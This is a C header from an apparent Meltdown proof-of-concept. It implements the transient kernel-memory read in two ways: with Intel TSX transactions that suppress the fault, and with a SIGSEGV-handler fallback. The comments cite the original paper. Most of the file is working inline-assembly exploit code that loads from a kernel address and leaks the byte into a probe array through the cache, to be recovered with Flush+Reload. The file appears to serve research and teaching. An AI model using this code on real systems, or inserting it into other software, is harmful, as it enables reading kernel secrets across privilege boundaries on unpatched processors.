/*
 * tsx.h — Intel TSX (Transactional Synchronization Extensions) Support
 *
 * CK: TSX is why v1 is dramatically faster than v0. in v0, every single
 * byte read requires a SIGSEGV → kernel trap → signal handler → siglongjmp.
 * that round trip through the kernel is expensive: 1000s of cycles minimum.
 *
 * TSX (specifically RTM — Restricted Transactional Memory) lets us wrap
 * a sequence of instructions in a "transaction". if anything inside the
 * transaction fails (like an illegal memory access), the transaction ABORTS.
 * crucially: the abort does NOT raise an exception to user space. instead,
 * execution jumps back to the _xbegin() call, which now returns an abort code.
 *
 * the hardware does this all internally without the OS ever knowing. no context
 * switch, no signal delivery, no siglongjmp. the "cost" of the abort is maybe
 * 10-20 cycles vs thousands for the SIGSEGV path.
 *
 * there's one more thing: TSX aborts on fault, BUT the cache effects from
 * within the transaction ARE NOT rolled back for the L3 cache. the paper
 * references Gruss et al. [19] for this property. it's what makes the attack
 * work: the probe array access inside the transaction loads a cache line, the
 * transaction aborts, but that cache line stays hot. we can Flush+Reload to
 * find it.
 *
 * paper reference: Section 5.2 (Exception Suppression using Intel TSX)
 *
 * requires: CPU with RTM support (Broadwell/Haswell 2013+, Skylake 2015+)
 *           gcc flag: -mrtm
 *
 * note: some CPUs have TSX disabled via microcode update (Intel SA-00079/0088).
 *       tsx_available() checks CPUID at runtime so we fall back gracefully.
 */

#ifndef TSX_H
#define TSX_H

#include <stdint.h>
#include <immintrin.h>      /* _xbegin, _xend, _XBEGIN_STARTED */

/*
 * check whether this CPU supports RTM (Restricted Transactional Memory)
 *
 * CK: CPUID leaf 7, sub-leaf 0, EBX bit 11 = RTM support.
 * HLE (Hardware Lock Elision) is bit 4 of the same register, but we
 * don't use HLE here. we only care about RTM (_xbegin/_xend/_xabort).
 */
static inline int tsx_available(void)
{
    unsigned int eax, ebx, ecx, edx;
    asm volatile(
        "cpuid"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : "a"(7), "c"(0)
        :
    );
    return (ebx >> 11) & 1;     /* RTM bit */
}

/*
 * the TSX transient instruction sequence
 *
 * CK: this is the same logic as Paper Listing 2 but wrapped in XBEGIN/XEND.
 * the structure is:
 *
 *   rv = _xbegin()               start transaction, save state
 *   if (rv == _XBEGIN_STARTED):  we're inside the transaction
 *       [illegal load from kernel address]
 *       [probe array access encoding the secret]
 *       _xend()                  commit (never actually reached — load aborts tx)
 *   else:
 *       [transaction was aborted — probe array state is already set]
 *
 * the _xend() call inside is never reached because the illegal memory access
 * causes the transaction to abort before _xend() can execute. that's fine —
 * the cache effect from the probe array access persists through the abort.
 *
 * no signal handler needed. no kernel trap. pure hardware exception suppression.
 *
 * Parameters:
 *   target     : kernel virtual address to read from
 *   probe      : probe_array base pointer
 */
static inline void meltdown_transient_tsx(uint64_t target,
                                           volatile uint8_t *probe)
{
    if (_xbegin() == _XBEGIN_STARTED) {
        /*
         * inside the hardware transaction.
         * same logic as v0's SIGSEGV path — Paper Listing 2.
         *
         * the illegal movb will cause the transaction to abort.
         * but before that: the shlq + movq execute speculatively and
         * load probe_array[secret * 4096] into L3 cache.
         * when the tx aborts, the cache line stays hot.
         */
        asm volatile(
            "xorq %%rax, %%rax\n\t"

            /* retry loop label */
            "1:\n\t"

            /* Step 1: illegal load — will abort the TSX transaction */
            "movb (%[target]), %%al\n\t"

            /* Step 2: encode secret as page offset */
            "shlq $12, %%rax\n\t"

            /* zero-bias retry (paper Section 5.2) */
            "jz 1b\n\t"

            /* encode into cache — the cache effect persists after tx abort */
            "movq (%[probe], %%rax, 1), %%rbx\n\t"

            :
            : [target] "r" (target),
              [probe]  "r" (probe)
            : "rax", "rbx", "memory"
        );

        /*
         * _xend() — this commits the transaction.
         * in practice, the illegal movb always causes an abort before we
         * get here, so this line is never executed. but it must be present
         * syntactically to properly pair with _xbegin().
         */
        _xend();
    }
    /*
     * whether the transaction committed (never) or aborted (always),
     * execution reaches here. the probe array cache state is set.
     * call scan_probe_array() to recover the secret.
     */
}

/*
 * the SIGSEGV fallback transient sequence
 *
 * CK: identical to v0's transient sequence. used when TSX is not available.
 * requires that sigsetjmp has already been called before this function.
 * the SIGSEGV handler will siglongjmp back past this call.
 */
static inline void meltdown_transient_signal(uint64_t target,
                                              volatile uint8_t *probe)
{
    asm volatile(
        "xorq %%rax, %%rax\n\t"
        "1:\n\t"
        "movb (%[target]), %%al\n\t"    /* illegal kernel load */
        "shlq $12, %%rax\n\t"
        "jz 1b\n\t"
        "movq (%[probe], %%rax, 1), %%rbx\n\t"
        :
        : [target] "r" (target),
          [probe]  "r" (probe)
        : "rax", "rbx", "memory"
    );
}

#endif /* TSX_H */
